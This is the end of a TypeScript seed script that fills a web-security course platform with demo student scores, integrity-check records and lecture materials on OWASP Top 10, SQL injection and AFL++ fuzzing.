    { studentId: 3, questioningAbility: 78, errorCorrection: 72, operationAbility: 80, designAbility: 65, knowledgeDecay: 20, academicIntegrity: 98, overallScore: 74, details: { note: "提问质量中等，操作规范" },             evaluatedBy: 2, createdAt: new Date("2026-01-20T10:00:00") },
    { studentId: 4, questioningAbility: 90, errorCorrection: 85, operationAbility: 92, designAbility: 80, knowledgeDecay: 15, academicIntegrity: 100, overallScore: 89, details: { note: "全面发展，表现优秀" },           evaluatedBy: 2, createdAt: new Date("2026-01-20T10:30:00") },
    { studentId: 5, questioningAbility: 65, errorCorrection: 60, operationAbility: 70, designAbility: 55, knowledgeDecay: 35, academicIntegrity: 95, overallScore: 58, details: { note: "基础知识掌握一般，需加强" },       evaluatedBy: 2, createdAt: new Date("2026-01-20T11:00:00") },
    { studentId: 6, questioningAbility: 82, errorCorrection: 78, operationAbility: 88, designAbility: 75, knowledgeDecay: 25, academicIntegrity: 97, overallScore: 80, details: { note: "操作能力强，设计能力有提升空间" }, evaluatedBy: 2, createdAt: new Date("2026-01-20T11:30:00") },
    { studentId: 7, questioningAbility: 70, errorCorrection: 68, operationAbility: 65, designAbility: 60, knowledgeDecay: 30, academicIntegrity: 96, overallScore: 64, details: { note: "潜力较大，需更多实践" },             evaluatedBy: 2, createdAt: new Date("2026-01-20T12:00:00") },
    { studentId: 8, questioningAbility: 88, errorCorrection: 82, operationAbility: 90, designAbility: 78, knowledgeDecay: 18, academicIntegrity: 99, overallScore: 85, details: { note: "综合表现优秀，漏洞质量高" },         evaluatedBy: 2, createdAt: new Date("2026-01-20T12:30:00") },
  ]);

  // ─────────────────────────────────────────────
  // 11. Integrity checks
  // ─────────────────────────────────────────────
  console.log("  → Creating integrity checks...");
  await db.insert(integrityChecks).values([
    { studentId: 3, checkType: "digital_similarity", targetId: 1, similarityScore: 0.15, details: { analysis: "与数字学员对话相似度低，独立完成" },                         riskLevel: "low",    isFlagged: false, reviewedBy: null, createdAt: new Date("2026-01-21T09:00:00") },
    { studentId: 4, checkType: "digital_similarity", targetId: 4, similarityScore: 0.12, details: { analysis: "代码风格与AI输出差异明显" },                                       riskLevel: "low",    isFlagged: false, reviewedBy: null, createdAt: new Date("2026-01-21T09:30:00") },
    { studentId: 5, checkType: "process_trace",      targetId: 8, similarityScore: 0.68, details: { analysis: "操作时间线集中，疑似短时间完成" },                                   riskLevel: "medium", isFlagged: true,  reviewedBy: 2,    reviewNote: "已约谈，确认为正常速度", createdAt: new Date("2026-01-21T10:00:00") },
    { studentId: 6, checkType: "digital_similarity", targetId: 10, similarityScore: 0.22, details: { analysis: "独立思考痕迹明显" },                                                    riskLevel: "low",    isFlagged: false, reviewedBy: null, createdAt: new Date("2026-01-21T10:30:00") },
    { studentId: 7, checkType: "pattern_analysis",   targetId: 13, similarityScore: 0.45, details: { analysis: "解题思路与某参考答案相似度中等" },                                   riskLevel: "medium", isFlagged: false, reviewedBy: null, createdAt: new Date("2026-01-21T11:00:00") },
    { studentId: 8, checkType: "digital_similarity", targetId: 15, similarityScore: 0.18, details: { analysis: "利用代码有个人风格" },                                                  riskLevel: "low",    isFlagged: false, reviewedBy: null, createdAt: new Date("2026-01-21T11:30:00") },
  ]);

  // ─────────────────────────────────────────────
  // 12. Classroom materials
  // ─────────────────────────────────────────────
  console.log("  → Creating classroom materials...");
  await db.insert(classroomMaterials).values([
    { id: 1, title: "第1讲：Web安全概述",         type: "ppt",     content: "课程介绍、OWASP Top 10概览",          fileUrl: null, fileSize: null, parsedContent: "Web安全是网络安全的核心分支。本次课程介绍OWASP Top 10：注入、身份认证失效、敏感数据泄露、XXE、访问控制缺失、安全配置错误、XSS、不安全反序列化、使用含已知漏洞的组件、不足的日志记录和监控。", createdBy: 2, createdAt: new Date("2025-09-01T08:00:00") },
    { id: 2, title: "第2讲：SQL注入实战",           type: "video",   content: "SQL注入原理与靶场实操",              fileUrl: null, fileSize: null, parsedContent: "SQL注入是Web安全中最经典也最危险的漏洞类型。本节课程从原理到实战，涵盖：联合查询注入、布尔盲注、时间盲注、堆叠注入。配合DVWA靶场进行实操训练。", createdBy: 2, createdAt: new Date("2025-09-08T08:00:00") },
    { id: 3, title: "实验指导书：Fuzzing入门",   type: "document", content: "AFL++安装与使用实验指导",          fileUrl: null, fileSize: null, parsedContent: "实验目标：掌握AFL++的基本使用方法。\n实验环境：Ubuntu 22.04\n步骤1：安装AFL++\n步骤2：编译目标程序\n步骤3：运行Fuzzing\n步骤4：分析崩溃样本", createdBy: 2, createdAt: new Date("2025-10-15T08:00:00") },
  ]);

  console.log("\n✅ Done! Demo data seeded successfully.");
  console.log("\n📋 Demo accounts:");
  console.log("  Admin:   张管理  (unionId: demo-admin)");
  console.log("  Teacher: 李教授  (unionId: demo-teacher)");
  console.log("  Student: 王小明  (unionId: demo-s1)");
  console.log("  Student: 赵思远  (unionId: demo-s2)  ← 优秀学生");
  console.log("  Student: 陈雨桐  (unionId: demo-s3)");
  console.log("  Student: 刘子轩  (unionId: demo-s4)");
  console.log("  Student: 孙悦琪  (unionId: demo-s5)");
  console.log("  Student: 周天宇  (unionId: demo-s6)  ← 优秀学生");
  process.exit(0);
}

seed().catch((err) => {
  console.error("❌ Seed failed:", err);
  process.exit(1);
});
